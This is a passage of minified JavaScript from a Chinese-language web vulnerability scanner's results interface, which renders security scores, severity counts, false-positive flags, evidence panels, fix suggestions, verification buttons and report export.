e.score=="number"?e.score:parseInt(e.score,10)||0,ii=e.summary||{critical:0,high:0,medium:0,low:0,info:0,total:0,fp_count:0};const t=typeof e.score=="number"?e.score:parseInt(e.score,10)||0,i=e.summary||{critical:0,high:0,medium:0,low:0,info:0,total:0},r=e.risk_level||"未知",s=e.url||"",a=document.getElementById("result-content")||document.getElementById("result-container");if(!a){setTimeout(()=>Un(e),0);return}let o="";o+=Is(t,r,i,s,e),e.quality&&e.quality.overall_score!==void 0&&(o+=Cs(e.quality,e.dedup_stats)),o+=Ss(Oe);const n=Oe.length>0?Oe[0]:null;o+='<div class="src-result-layout">',o+='<div class="src-result-sidebar">'+Ls(Oe,Rt)+"</div>",o+='<div class="src-result-detail" id="src-detail-panel">'+vi(n)+"</div>",o+="</div>",a.innerHTML=o,Os(),zs()}function Cs(e,t){const i=e.overall_score||0,r=i>=80?"#73c990":i>=60?"#f0a732":"#c75450",s=e.coverage_score||0,a=e.reliability_score||0,o=e.depth_score||0,n=e.recommendations||[],l=e.coverage_breakdown||{},u=e.reliability_breakdown||{},v=l.types_detected||[],d=t||{},p=d.original_count!==void 0?`<div class="src-quality-dedup">
         <span class="src-quality-label">去重统计</span>
         <span class="src-quality-stat">原始 ${d.original_count||0}</span>
         <span class="src-quality-arrow">→</span>
         <span class="src-quality-stat highlight">${d.deduplicated_count||0}</span>
         ${d.duplicate_count>0?`<span class="src-quality-tag">移除重复 ${d.duplicate_count}</span>`:""}
         ${d.correlation_groups>0?`<span class="src-quality-tag">关联组 ${d.correlation_groups}</span>`:""}
       </div>`:"",h=u.fp_rate!==void 0?(u.fp_rate*100).toFixed(0)+"%":"-",m=u.high_confidence_rate!==void 0?(u.high_confidence_rate*100).toFixed(0)+"%":"-";return`
    <div class="src-quality-panel" id="src-quality-panel">
      <div class="src-quality-header" id="src-quality-toggle">
        <div class="src-quality-score-wrap">
          <div class="src-quality-ring" style="border-color:${r}">
            <span style="color:${r};font-size:22px;font-weight:700">${i}</span>
          </div>
          <span class="src-quality-title">扫描可信度</span>
        </div>
        <div class="src-quality-bars">
          <div class="src-quality-bar-row">
            <span class="src-quality-bar-label">覆盖度</span>
            <div class="src-quality-bar"><div class="src-quality-bar-fill" style="width:${s}%;background:${s>=80?"#73c990":s>=60?"#f0a732":"#c75450"}"></div></div>
            <span class="src-quality-bar-val">${s}</span>
          </div>
          <div class="src-quality-bar-row">
            <span class="src-quality-bar-label">可靠性</span>
            <div class="src-quality-bar"><div class="src-quality-bar-fill" style="width:${a}%;background:${a>=80?"#73c990":a>=60?"#f0a732":"#c75450"}"></div></div>
            <span class="src-quality-bar-val">${a}</span>
          </div>
          <div class="src-quality-bar-row">
            <span class="src-quality-bar-label">深度</span>
            <div class="src-quality-bar"><div class="src-quality-bar-fill" style="width:${o}%;background:${o>=80?"#73c990":o>=60?"#f0a732":"#c75450"}"></div></div>
            <span class="src-quality-bar-val">${o}</span>
          </div>
        </div>
        <button class="src-quality-expand" id="src-quality-expand-btn">展开</button>
      </div>
      <div class="src-quality-detail" id="src-quality-detail" style="display:none">
        <div class="src-quality-grid">
          <div class="src-quality-section">
            <div class="src-quality-section-title">覆盖说明</div>
            <div class="src-quality-section-body">
              <div class="src-quality-kv"><span>检测漏洞类型</span><code>${v.length} 种</code></div>
              <div class="src-quality-kv"><span>类型列表</span><code>${w(v.join(", ")||"-")}</code></div>
              <div class="src-quality-kv"><span>总发现数</span><code>${l.total_findings||0}</code></div>
            </div>
          </div>
          <div class="src-quality-section">
            <div class="src-quality-section-title">可信度与复核</div>
            <div class="src-quality-section-body">
              <div class="src-quality-kv"><span>误报率</span><code>${h}</code></div>
              <div class="src-quality-kv"><span>高置信度比例</span><code>${m}</code></div>
              <div class="src-quality-kv"><span>建议复核数</span><code>${u.fp_count||0}</code></div>
              <div class="src-quality-kv"><span>高置信度数</span><code>${u.high_confidence_count||0}</code></div>
              <div class="src-quality-kv"><span>确认数</span><code>${l.confirmed_count||0}</code></div>
            </div>
          </div>
        </div>
        ${p}
        ${n.length>0?`
          <div class="src-quality-recommendations">
            <div class="src-quality-section-title">建议</div>
            <ul class="src-quality-rec-list">
              ${n.map(f=>`<li>${w(f)}</li>`).join("")}
            </ul>
          </div>
        `:""}
      </div>
    </div>
  `}function zs(){const e=document.getElementById("src-quality-toggle"),t=document.getElementById("src-quality-detail"),i=document.getElementById("src-quality-expand-btn");!e||!t||!i||(e.addEventListener("click",function(r){if(r.target===i)return;const s=t.style.display!=="none";t.style.display=s?"none":"block",i.textContent=s?"查看明细":"收起"}),i.addEventListener("click",function(r){r.stopPropagation();const s=t.style.display!=="none";t.style.display=s?"none":"block",i.textContent=s?"查看明细":"收起明细"}))}function Ts(e){return e.slice().sort((t,i)=>{const r=pn(t.verification_status),s=pn(i.verification_status);if(r!==s)return r-s;const a=t.is_likely_fp?1:0,o=i.is_likely_fp?1:0;if(a!==o)return a-o;const n=li[(t.severity||"").toLowerCase()]??99,l=li[(i.severity||"").toLowerCase()]??99;return n!==l?n-l:(i.severity_score||0)-(t.severity_score||0)})}function pn(e){const t=String(e||"").toLowerCase();return t==="confirmed"?0:t==="probable"?1:t==="suspected"?2:3}function qn(e){const t=(e||[]).join(" ").toLowerCase(),i=[];return/cloudflare|akamai|incapsula|sucuri|cdn|waf|challenge|verify you are human|security check|bot detection/.test(t)&&i.push("CDN / WAF / 挑战页"),/login|log in|sign in|authentication|认证墙|password|csrf token/.test(t)&&i.push("登录墙 / 认证页"),/soft 404|page not found|not found|does not exist|模板错误页|通用错误页|404/.test(t)&&i.push("软 404 / 模板错误页"),i.length===0&&e&&e.length>0&&i.push("建议复核"),i}function Is(e,t,i,r,s){const a=ti(e);si(e);const o=Tn(t),n=s.duration_ms?`<span class="meta-item">耗时 ${s.duration_ms}ms</span>`:"",l=s.scan_id?`<span class="meta-item">扫描 #${s.scan_id}</span>`:"",u=s.report_share_id?`<span class="meta-item">报告 ${w(s.report_share_id)}</span>`:"",v=s.scan_id&&me()?'<button class="src-export-btn" id="src-export-markdown" title="导出 SRC 格式 Markdown 报告">导出 SRC 报告</button>':"",p=(s.quality||{}).overall_score||0,h=p>0?`<span class="meta-item" style="color:${p>=80?"#73c990":p>=60?"#f0a732":"#c75450"}">质量 ${p}分</span>`:"",m=s.verification_stats||{},f=m.enabled?`<span class="meta-item verification-badge">
        <span class="v-confirmed" title="已验证">${m.confirmed||0}</span>
        <span class="v-probable" title="已验证/可信">${m.probable||0}</span>
        <span class="v-suspected" title="待人工复核">${m.suspected||0}</span>
       </span>`:"",y=i.total||0,b=i.fp_count||0,k=Math.max(0,y-b),x=i.critical||0,z=i.high||0,C=i.medium||0,R=i.low||0,O=i.info||0,j=x+z>0?"优先关闭已确认高危暴露面，再安排复测确认修复是否生效。":C>0?"先处理中危项，再复扫验证修复是否生效。":"当前结果偏健康，可作为客户基线留存并持续监控。",P="本次检测共输出 "+y+" 项结果，其中 "+k+" 项建议优先处置，"+b+" 项建议复核。",H="本报告适用于授权范围内的客户交付、复测留档与整改跟踪，已优先突出高风险、已验证项与待复核项，便于直接进入处置流程。",K=s.scan_id?'<div class="src-report-action-hint src-report-action-hint-alert">建议优先处置已验证项，再安排人工复核建议复核项。</div>':"",E=Es(Oe,i),$=E.priorities.map((c,B)=>`<div class="src-report-priority-item"><span class="src-report-priority-index">${B+1}</span><span>${w(c)}</span></div>`).join("");return`
    <div class="src-report-header fade-in-up">
      <div class="src-score-wrap">
        <div class="src-score-ring" style="background:${a};color:#fff">
          <div class="src-score-value">${e}</div>
          <div class="src-score-label">安全评分</div>
        </div>
      </div>
      <div class="src-report-meta">
        <div class="src-report-title-row">
          <span class="risk-badge ${o}">${w(t)}</span>
          <span class="src-report-url">${w(r)}</span>
        </div>
        <div class="src-report-stats">
          <div class="src-stat critical"><div class="num">${x}</div><div class="label">严重</div></div>
          <div class="src-stat high"><div class="num">${z}</div><div class="label">高危</div></div>
          <div class="src-stat medium"><div class="num">${C}</div><div class="label">中危</div></div>
          <div class="src-stat low"><div class="num">${R}</div><div class="label">低危</div></div>
          <div class="src-stat info"><div class="num">${O}</div><div class="label">信息</div></div>
          <div class="src-stat total"><div class="num">${y}</div><div class="label">总计</div></div>
          <div class="src-stat" style="background:rgba(115,201,144,0.08)"><div class="num" style="color:#73c990">${k}</div><div class="label">待处理</div></div>
        </div>
        <div class="src-report-submeta">
          ${l}${n}${u}${h}${f}
          <span class="meta-item">发现于 ${fi(s.discovered_at||new Date().toISOString())}</span>
        </div>
        <div class="src-report-actions">
          ${v}
          <button class="src-export-btn" id="src-copy-summary" title="复制当前报告摘要">复制摘要</button>
        </div>
        <div class="src-report-summary">${w(P)}</div>
        <div class="src-report-intro">${w(H)}</div>
        <div class="src-report-exec-summary">
          <div class="src-report-exec-title">执行摘要</div>
          <div class="src-report-exec-text">结果已按风险等级、验证状态、证据完整度和可信度分层整理，建议复核项已单独标出，适合直接用于客户沟通、整改排期与验收留档。</div>
        </div>
        <div class="src-report-capability">
          <div class="src-report-capability-title">管理层关注</div>
          <div class="src-report-capability-text">${w(E.managementSummary)}</div>
        </div>
        <div class="src-report-capability">
          <div class="src-report-capability-title">检测摘要</div>
          <div class="src-report-capability-grid">
            <div class="src-report-capability-item"><span>已验证</span><strong>${m.confirmed||0}</strong></div>
            <div class="src-report-capability-item"><span>建议复核</span><strong>${b}</strong></div>
            <div class="src-report-capability-item"><span>当前重点</span><strong>控制误报 / 保证可交付</strong></div>
          </div>
          <div class="src-report-capability-text">当前更适合做基础安全检测、证据展示、复测验证和整改跟踪；遇到登录墙、WAF/CDN、软 404 等场景会自动降权提示，优先保证结果可信与可交付。</div>
        </div>
        <div class="src-report-next-step">
          <div class="src-report-next-step-title">修复优先级路线</div>
          <div class="src-report-next-step-text">${w(j)}${b>0?" 当前已识别 "+b+" 项建议复核结果，默认优先显示可信项，便于快速进入处置流程。":""}</div>
          <div class="src-report-priority-list">${$}</div>
          <div style="display:flex;gap:8px;flex-wrap:wrap;margin-top:10px">
            <button class="src-filter-btn" onclick="navigateTo('tickets')">工单</button>
            <button class="src-filter-btn" onclick="navigateTo('fixer')">修复</button>
          </div>
          ${K}
        </div>
      </div>
    </div>
  `}function Ls(e,t){let i=at?e.filter(a=>!a.is_likely_fp):e,r=e.length-i.length,s='<div class="src-list-header">结果列表 <span class="src-list-count">'+i.length+"</span>";return s+='<button class="src-filter-btn" data-action="toggle-fp-filter" title="切换建议复核项显示">'+(at?"显示全部":"优先可信项")+"</button>",r>0&&(s+='<span class="src-filter-note">已隐藏 '+r+" 项</span>"),s+="</div>",s+='<div class="src-list-items">',e.length===0?s+='<div class="src-empty">'+(at?"筛选下没有结果":"暂无结果")+"</div>":i.forEach((a,o)=>{const n=(a.severity||"info").toLowerCase(),l=jn[n]||"info",u=o===t?"active":"",v=a.parameter?`<code class="src-list-param">${w(a.parameter)}</code>`:"",d=String(a.type||"").toLowerCase(),p=Hn[d]||(a.type?String(a.type).toUpperCase():""),h=p?`<span class="src-list-type">${w(p)}</span>`:"",m=`<span class="src-list-surface">${w(Nn(a))}</span>`,f=a.url?new URL(a.url,window.location.href).hostname:"",y=a.url?new URL(a.url,window.location.href).pathname:"",b=qn(Array.isArray(a.fp_reasons)?a.fp_reasons:[]),k=b.length>0?b[0]:"待人工复核",x=a.is_likely_fp?`<span class="src-list-fp-tag src-list-fp-tag-alert" title="建议复核">${w(k)}</span>`:"",z=a.correlation_group?`<span class="src-list-corr" title="关联组 ${we(a.correlation_group)}（${a.correlation_size||0} 个相关）">${w(a.correlation_group)}</span>`:"",C=a.merged_count>1?`<span class="src-list-merged" title="合并了 ${a.merged_count} 个重复项">×${a.merged_count}</span>`:"",R=a.finding_status||a.verification_status,O=a.status_label||{confirmed:"已确认",excluded:"已排除",suspected:"疑似",unverified:"未验证",probable:"疑似"}[R]||"未验证",j=R?`<span class="src-list-v ${w(R)}" title="${we(O)}">${w(O)}</span>`:"",P=a.user_feedback?a.user_feedback.is_false_positive?'<span class="src-list-fb fp" title="已标记误报">误报</span>':'<span class="src-list-fb confirmed" title="已确认">确认</span>':"",H=String(a.adjusted_confidence||a.confidence||"medium"),K=H==="high"?"高可信":H==="medium"?"中可信":H==="low"?"低可信":H;s+=`
        <div class="src-list-item ${u} ${l}" data-index="${o}">
          <div class="src-list-row top">
            <span class="src-sev-badge ${l}">${Fn[n]}</span>
            <span class="src-list-title" title="${we(a.title||"")}">${w(a.title||"未命名漏洞")}</span>
            ${j}${P}${x}${C}
          </div>
          <div class="src-list-row meta">
            ${h}
            ${m}
            ${v}
            <span class="src-list-host" title="${we(a.url||"")}">${w(f)}${w(y)}</span>
            <span class="src-list-confidence ${w(H)}">${w(K)}</span>
            ${z}
          </div>
        </div>
      `}),s+="</div>",s}function vi(e,t){if(!e)return'<div class="src-empty-detail">从左侧选择一项查看证据和建议</div>';const i=(e.severity||"info").toLowerCase(),r=jn[i]||"info",s=Fn[i]||"信息",a=e.evidence||{},o=e.location_detail||{},n={open:"待处理",confirmed:"已确认",false_positive:"误报",fixed:"已修复",unverified:"未验证",suspected:"疑似",excluded:"已排除"},l=e.finding_status||e.status||"unverified",u=Array.isArray(e.fp_reasons)?e.fp_reasons:[],v=qn(u),d=e.is_likely_fp?`<div class="src-fp-banner">
        <div class="src-fp-banner-title">疑似防护页 / 误报，建议优先复核</div>
        <div class="src-fp-banner-desc">${w(v.length>0?v.join(" · "):"页面更像 CDN/WAF 拦截、登录墙、软 404 或挑战页，而不是可直接利用的漏洞。")}</div>
      </div>`:"";let p='<div class="src-detail-card fade-in-up">';if(p+=`<div class="src-detail-header">
    <div class="src-detail-title-row">
      <span class="src-detail-severity ${r}">${s}</span>
      <h2 class="src-detail-title">${w(e.title||"未命名漏洞")}</h2>
      <span class="src-detail-status ${l}">${n[l]||l}</span>
    </div>
    <div class="src-detail-subtitle">
      <code class="src-detail-id">${w(e.id||"")}</code>
      <span class="src-detail-type">${w(Hn[String(e.type||"").toLowerCase()]||String(e.type||"").toUpperCase())}</span>
      ${e.cwe_id?`<span class="src-detail-cwe" title="Common Weakness Enumeration">${w(e.cwe_id)}</span>`:""}
      ${e.owasp_category?`<span class="src-detail-owasp">${w(e.owasp_category)}</span>`:""}
      ${e.cvss_score?`<span class="src-detail-cvss" title="${w(e.cvss_vector||"")}">CVSS ${e.cvss_score}</span>`:""}
      ${e.severity_score?`<span class="src-detail-score">评分 ${e.severity_score}/10</span>`:""}
      <span class="src-detail-confidence">置信度 ${w((e.adjusted_confidence||e.confidence||"medium").toString())}</span>
      ${e.verification_status?`<span class="src-detail-verify-badge ${e.verification_status}">${e.verification_status==="confirmed"?"已验证":e.verification_status==="probable"?"可复现":"待人工复核"}</span>`:""}
      ${e.is_likely_fp?'<span class="src-detail-fp-badge src-detail-fp-badge-alert">疑似防护页</span>':""}
      ${e.user_feedback?e.user_feedback.is_false_positive?'<span class="src-detail-fp-badge" title="您误报">已标记误报</span>':'<span class="src-detail-verify-badge verified" title="您已确认">客户确认</span>':""}
    </div>
    ${d}
  </div>`,p+=`<div class="src-detail-tabs">
    <button class="src-detail-tab active" data-tab="overview">概览</button>
    <button class="src-detail-tab" data-tab="evidence">请求 / 响应</button>
    <button class="src-detail-tab" data-tab="fix">修复</button>
  </div>`,p+='<div class="src-detail-panel active" data-panel="overview">',e.fp_score!==void 0||e.verification_score!==void 0||e.fp_reasons&&e.fp_reasons.length>0){if(p+=`<div class="src-detail-section">
      <div class="src-section-title">可信度与证据等级</div>
      <div class="src-section-body">`,e.fp_score!==void 0){const x=(e.fp_score*100).toFixed(0),z=e.fp_score>=.5?"#c75450":e.fp_score>=.3?"#f0a732":"#73c990";p+=`<div class="src-kv"><span class="src-k">误报概率</span><span class="src-v" style="color:${z}">${x}%</span></div>`}if(e.verification_score!==void 0){const x=e.verification_score>=80?"#73c990":e.verification_score>=60?"#f0a732":"#c75450";p+=`<div class="src-kv"><span class="src-k">验证得分</span><span class="src-v" style="color:${x}">${e.verification_score}/100</span></div>`}const b=e.verification_metadata||{},k=Array.isArray(b.techniques)?b.techniques:[];if(k.length>0){let x='<div style="margin-top:4px">';k.forEach(z=>{const C=!!(z&&z.passed),R=z&&(z.note||z.detail)||"";x+=`<div style="font-size:12px;color:var(--text-secondary);line-height:1.9"><span style="color:${C?"#73c990":"#c75450"};font-weight:700;margin-right:4px">${C?"✓":"✗"}</span>${w(z&&z.name||"未命名技术")}${R?` <span style="color:var(--text-tertiary)">— ${w(R)}</span>`:""}</div>`}),x+="</div>",p+=`<div class="src-kv"><span class="src-k">验证证据链</span><span class="src-v">${x}</span></div>`}else e.verification_techniques&&e.verification_techniques.length>0&&(p+=`<div class="src-kv"><span class="src-k">验证技术</span><span class="src-v">${w(e.verification_techniques.join(", "))}</span></div>`);b.summary&&(p+=`<div class="src-kv"><span class="src-k">验证结论</span><span class="src-v" style="color:var(--text-primary)">${w(b.summary)}</span></div>`),e.fp_reasons&&e.fp_reasons.length>0&&(p+=`<div class="src-fp-reasons"><ul>${e.fp_reasons.map(x=>`<li>${w(x)}</li>`).join("")}</ul></div>`),p+="</div></div>"}p+=`<div class="src-detail-section">
    <div class="src-section-title">漏洞描述</div>
    <div class="src-section-body">${w(e.description||"暂无描述")}</div>
  </div>`,p+=`<div class="src-detail-section">
    <div class="src-section-title">实际影响</div>
    <div class="src-section-body">${w(e.impact||"暂无影响说明")}</div>
  </div>`,p+=`<div class="src-detail-section">
    <div class="src-section-title">精准位置</div>
    <div class="src-section-body">
      <div class="src-kv"><span class="src-k">URL</span><code class="src-v">${w(o.url||e.url||"")}</code></div>
      ${o.method?`<div class="src-kv"><span class="src-k">方法</span><code class="src-v">${w(o.method)}</code></div>`:""}
      ${o.parameter||e.parameter?`<div class="src-kv"><span class="src-k">参数</span><code class="src-v">${w(o.parameter||e.parameter)}</code></div>`:""}
      ${o.parameter_type?`<div class="src-kv"><span class="src-k">参数类型</span><code class="src-v">${w(o.parameter_type)}</code></div>`:""}
      ${o.code_location?`<div class="src-kv"><span class="src-k">代码位置</span><code class="src-v">${w(o.code_location)}</code></div>`:""}
      ${o.snippet?`<div class="src-kv"><span class="src-k">上下文</span><span class="src-v">${w(o.snippet)}</span></div>`:""}
      ${!o.url&&e.location?`<div class="src-kv"><span class="src-k">位置</span><span class="src-v">${w(e.location)}</span></div>`:""}
    </div>
  </div>`,Array.isArray(e.reproduce_steps)&&e.reproduce_steps.length>0&&(p+=`<div class="src-detail-section">
      <div class="src-section-title">复测步骤</div>
      <ol class="src-repro-steps">`,e.reproduce_steps.forEach(b=>{p+=`<li>${w(b)}</li>`}),p+="</ol></div>"),p+="</div>",p+='<div class="src-detail-panel" data-panel="evidence">',p+=Bs(a,e),p+="</div>",p+='<div class="src-detail-panel" data-panel="fix">';const h=e.fix_suggestion||"暂无建议",m=h.split(/\n+/).map(b=>b.trim()).filter(Boolean),f=m[0]||"暂无建议",y=m.slice(1,4);return p+=`<div class="src-detail-section">
    <div class="src-section-title">修复结论</div>
    <div class="src-section-body">
      <div style="font-weight:700;margin-bottom:6px;color:var(--text-primary)">${w(f)}</div>
      <div style="font-size:12px;color:var(--text-secondary);line-height:1.7">${w(h)}</div>
    </div>
  </div>`,y.length>0&&(p+=`<div class="src-detail-section">
      <div class="src-section-title">实施步骤</div>
      <div class="src-section-body"><ol style="margin:0;padding-left:18px;line-height:1.8;color:var(--text-secondary)">`,y.forEach(b=>{p+=`<li>${w(b)}</li>`}),p+="</ol></div></div>"),p+=`<div class="src-detail-section">
    <div class="src-section-title">修复完成后的检查</div>
    <div class="src-section-body"><ul style="margin:0;padding-left:18px;line-height:1.8;color:var(--text-secondary)">
      <li>重新扫描同一地址，确认对应漏洞已消失。</li>
      <li>核对安全头、Cookie、重定向或页面响应是否符合预期。</li>
      <li>如果为高危项，建议先在测试环境验证再发布到生产。</li>
    </ul></div>
  </div>`,p+=As(e.fix_code||{}),p+="</div>",Array.isArray(e.references)&&e.references.length>0&&(p+=`<div class="src-detail-section">
      <div class="src-section-title">参考资料</div>
      <ul class="src-references">`,e.references.forEach(b=>{p+=`<li><a href="${we(b)}" target="_blank" rel="noopener">${w(b)}</a></li>`}),p+="</ul></div>"),je&&me()&&(p+=`<div class="src-detail-actions">
      <button class="src-action-btn verify" data-action="poc" data-finding-id="${we(e.id||"")}" title="用多技术交叉验证确认该漏洞是否真实可利用，并给出证据链">🔬 PoC 验证</button>
      <button class="src-action-btn verify" data-action="verify" data-finding-id="${we(e.id||"")}" title="重新请求目标并尝试验证是否仍可复现">复测验证</button>
      <button class="src-action-btn false-positive" data-action="fp" data-finding-id="${we(e.id||"")}" title="如果你判断该项不是实际漏洞，可标记为误报或观察项">标记复核</button>
      <button class="src-action-btn confirm" data-action="confirm" data-finding-id="${we(e.id||"")}" title="如果你确认该项真实存在，可标记为有效漏洞并进入修复流程">确认有效</button>
      <button class="src-action-btn ticket" data-action="ticket" data-finding-id="${we(e.id||"")}" title="将该漏洞转为修复工单并跟踪处理">转工单</button>
    </div>`),p+=`<div class="src-detail-footer">
    <span>发现时间：${fi(e.discovered_at||"")}</span>
  </div>`,p+="</div>",p}function Bs(e,t){const i=!!e.request,r=!!e.response,s=!!e.payload,a=!!e.screenshot,o=!!e.notes,n=!!e.matched_signature,l=un(e.request),u=un(e.response);let v='<div class="src-detail-section">';(s||n||o)&&(v+=`<div class="src-section-title">命中信息</div>
    <div class="src-section-body src-evidence-meta">`,s&&(v+=`<div class="src-evidence-row">
        <span class="src-evidence-label">Payload</span>
        <code class="src-payload">${w(e.payload)}</code>
        <button class="src-copy-btn" data-copy="${we(e.payload)}">复制</button>
      </div>`),n&&(v+=`<div class="src-evidence-row">
        <span class="src-evidence-label">命中签名</span>
        <code class="src-signature">${w(e.matched_signature)}</code>
      </div>`),o&&(v+=`<div class="src-evidence-row">
        <span class="src-evidence-label">备注</span>
        <span>${w(e.notes)}</span>
      </div>`),v+="</div>"),v+=`<div class="src-section-title">证据</div>
    <div class="src-section-body src-evidence-meta">`;const d=t.finding_status||t.verification_status||(t.is_likely_fp?"suspected":"unverified"),p=t.status_label||{confirmed:"已确认",excluded:"已排除",suspected:"疑似",unverified:"未验证",probable:"疑似"}[d]||"未验证",h=d==="confirmed"?"A级（已确认）":d==="suspected"?"B级（疑似）":d==="excluded"?"排除":"C级（未验证）",m=e.location||e.position||e.selector||e.header||e.parameter||e.path||e.url||"";return v+=`<div class="src-evidence-row"><span class="src-evidence-label">可信度</span><span>${w(p)}</span></div>`,v+=`<div class="src-evidence-row"><span class="src-evidence-label">证据等级</span><span>${w(h)}</span></div>`,m&&(v+=`<div class="src-evidence-row"><span class="src-evidence-label">命中位置</span><span>${w(m)}</span></div>`),v+=`<div class="src-evidence-row"><span class="src-evidence-label">误报概率</span><span>${t.fp_score!==void 0?(t.fp_score*100).toFixed(0)+"%":"—"}</span></div>`,l&&(v+=`<div class="src-evidence-row"><span class="src-evidence-label">请求摘要</span><span>${w(l)}</span></div>`),u&&(v+=`<div class="src-evidence-row"><span class="src-evidence-label">响应摘要</span><span>${w(u)}</span></div>`),v+="</div>",(i||r)&&(v+=`<div class="src-section-title">HTTP 流量</div>
    <div class="src-traffic-viewer">`,i&&(v+=`<div class="src-traffic-panel">
        <div class="src-traffic-header">
          <span>请求</span>
          <button class="src-copy-btn" data-copy="${we(e.request)}">复制</button>
        </div>
        <pre><code>${w(e.request)}</code></pre>
      </div>`),r&&(v+=`<div class="src-traffic-panel">
        <div class="src-traffic-header">
          <span>响应</span>
          <button class="src-copy-btn" data-copy="${we(e.response)}">复制</button>
        </div>
        <pre><code>${w(e.response)}</code></pre>
      </div>`),v+="</div>"),a&&(v+=`<div class="src-screenshot-row">
      <span class="src-evidence-label">截图</span>
      <img src="${we(e.screenshot)}" alt="证据截图" loading="lazy">
    </div>`),!i&&!r&&!s&&!a&&!o&&!n&&(v+=`<div class="src-section-title">证据</div>
    <div class="src-section-body"><div class="src-no-evidence">无详细技术证据</div></div>`),v+="</div>",v}function un(e){if(!e)return"";const t=String(e).split(/\r?\n/).map(n=>n.trim()).filter(Boolean);if(!t.length)return"";const i=t.find(n=>/^HTTP\/\d/i.test(n)),r=t.find(n=>/^(GET|POST|PUT|PATCH|DELETE|HEAD|OPTIONS)\s+/i.test(n)),s=r?r.split(/\s+/).slice(0,2).join(" "):"",a=t.filter(n=>/^[A-Za-z0-9\-]+:\s*/.test(n)).slice(0,3),o=[];return i&&o.push(i.replace(/^HTTP\/\d\.\d\s*/i,"HTTP ")),s&&o.push(s),a.length&&o.push(a.join(" | ")),o.join(" · ").slice(0,220)}function As(e){const i=[{key:"nginx",label:"Nginx"},{key:"apache",label:"Apache"},{key:"express",label:"Express"},{key:"flask",label:"Flask"},{key:"spring_boot",label:"Spring Boot"},{key:"cloudflare",label:"Cloudflare"},{key:"generic",label:"通用"}].filter(s=>e[s.key]);if(i.length===0)return"";let r=`<div class="src-detail-section">
    <div class="src-section-title">修复代码</div>
    <div class="src-fix-tabs">`;return i.forEach(s=>{const a=s.key===yt?"active":"";r+=`<button class="src-fix-tab ${a}" data-tab="${s.key}">${s.label}</button>`}),r+="</div>",i.forEach(s=>{const a=s.key===yt?"active":"hidden";r+=`<div class="src-fix-panel ${a}" data-panel="${s.key}">
      <pre><code>${w(e[s.key])}</code></pre>
      <button class="src-copy-btn" data-copy="${we(e[s.key])}">复制代码</button>
    </div>`}),r+="</div>",r}function Os(){const e=document.getElementById("result-content")||document.getElementById("result-container");!e||e.dataset.srcResultBound==="1"||(e.dataset.srcResultBound="1",e.addEventListener("click",function(t){const i=t.target.closest(".src-list-item");if(i){const u=parseInt(i.dataset.index,10);Fs(u);return}const r=t.target.closest(".src-detail-tab");if(r){const u=r.dataset.tab,v=r.closest(".src-detail-card");if(!v)return;v.querySelectorAll(".src-detail-tab").forEach(d=>d.classList.remove("active")),r.classList.add("active"),v.querySelectorAll(".src-detail-panel").forEach(d=>{d.classList.toggle("active",d.dataset.panel===u)});return}const s=t.target.closest(".src-fix-tab");if(s){yt=s.dataset.tab,document.querySelectorAll(".src-fix-tab").forEach(u=>u.classList.remove("active")),s.classList.add("active"),document.querySelectorAll(".src-fix-panel").forEach(u=>{u.classList.toggle("active",u.dataset.panel===yt),u.classList.toggle("hidden",u.dataset.panel!==yt)});return}const a=t.target.closest(".src-copy-btn");if(a){const u=a.dataset.copy||"";Ft(u).then(()=>I("已复制到剪贴板"));return}const o=t.target.closest(".src-export-btn");if(o){o.id==="src-copy-summary"?Ms():Rs();return}const n=t.target.closest(".src-filter-btn");if(n&&n.dataset.action==="toggle-fp-filter"){at=!at;const u=at?Oe.filter(d=>!d.is_likely_fp):Oe;Rt=0;const v=document.getElementById("src-detail-panel");v&&(v.innerHTML=vi(u[0]));return}t.target.closest(".src-action-btn")&&Ps(t)}))}async function Ms(){if(!je)return;const t=Array.from(document.querySelectorAll(".finding-card")).slice(0,3).map((s,a)=>{const o=s.querySelector(".finding-title"),n=s.querySelector(".finding-severity");return`${a+1}. ${o?o.textContent.trim():"未命名项"}${n?`（${n.textContent.trim()}）`:""}`}).filter(Boolean),i=Math.max(0,(ii.total||0)-(ii.fp_count||0)),r=["报告摘要","扫描 ID: "+je,"URL: "+Wi,"安全评分: "+$n,"总计: "+(ii.total||0),"待处理: "+i,t.length?`重点项:
`+t.join(`
`):"重点项: 无","建议: 优先处理高危和严重项，修复后复测。"].join(`
`);await Ft(r),I("报告摘要已复制")}async function Rs(){if(je)try{const t=await(await fs({scan_id:je,format:"markdown"})).blob(),i=URL.createObjectURL(t),r=document.createElement("a");r.href=i,r.download=`src-report-${je}.md`,document.body.appendChild(r),r.click(),document.body.removeChild(r),URL.revokeObjectURL(i),I("SRC 报告已开始下载")}catch(e){I("导出失败："+(e&&e.message?e.message:"未知错误"))}}async function Ps(e){const t=e.target.closest(".src-action-btn")||e.currentTarget,i=t.dataset.action,r=t.dataset.findingId,s=Oe.find(n=>n.id===r);if(!je||!s)return;if(i==="verify"){t.textContent="验证中...",t.disabled=!0;try{const n=await gs({scan_id:je,finding_id:r,url:s.url||Wi});if(n&&n.success){const l=n.reproducible===!0?"仍可复现":n.reproducible===!1?"已无法复现":"需人工复测";I(`验证完成：${l}`)}else I("验证失败："+(n&&n.error?n.error:"未知错误"))}catch{I("验证请求失败")}finally{t.textContent="验证复现",t.disabled=!1}return}if(i==="poc"){t.textContent="验证中...",t.disabled=!0;try{const n=await vs({scan_id:je,finding_id:r});if(n&&n.success){const l=Oe.findIndex(p=>p.id===r);l>=0&&n.finding&&(Oe[l]=n.finding);const u=n.verification_status;I(`PoC 验证完成：${u==="confirmed"?"已确认可利用":u==="probable"?"高度可疑（建议人工确认）":"证据不足，建议人工复核"}（得分 ${n.verification_score}/100）`);const d=document.getElementById("src-detail-panel");if(d){const p=l>=0?Oe[l]:s;d.innerHTML=vi(p,l>=0?l:Rt)}}else I("验证失败："+(n&&n.error?n.error:"未知错误"))}catch{I("验证请求失败")}finally{t.textContent="🔬 PoC 验证",t.disabled=!1}return}const a=i==="fp"?"标记中...":i==="ticket"?"创建中...":"提交中...",o=i==="fp"?"标记误报":i==="ticket"?"工单":"确认有效";t.textContent=a,t.disabled=!0;try{if(i==="ticket"){const n=await ns({scan_id:je,finding_name:s.title||r,severity:s.severity||"low",fix_code:s.fix_code&&s.fix_code.generic?s.fix_code.generic:"",notes:s.fix_suggestion||s.description||""});n&&n.success?(I("工单已创建"),setTimeout(function(){ws("tickets")},300)):I("工单失败："+(n&&n.error?n.error:"未知错误"))}else{const n=await 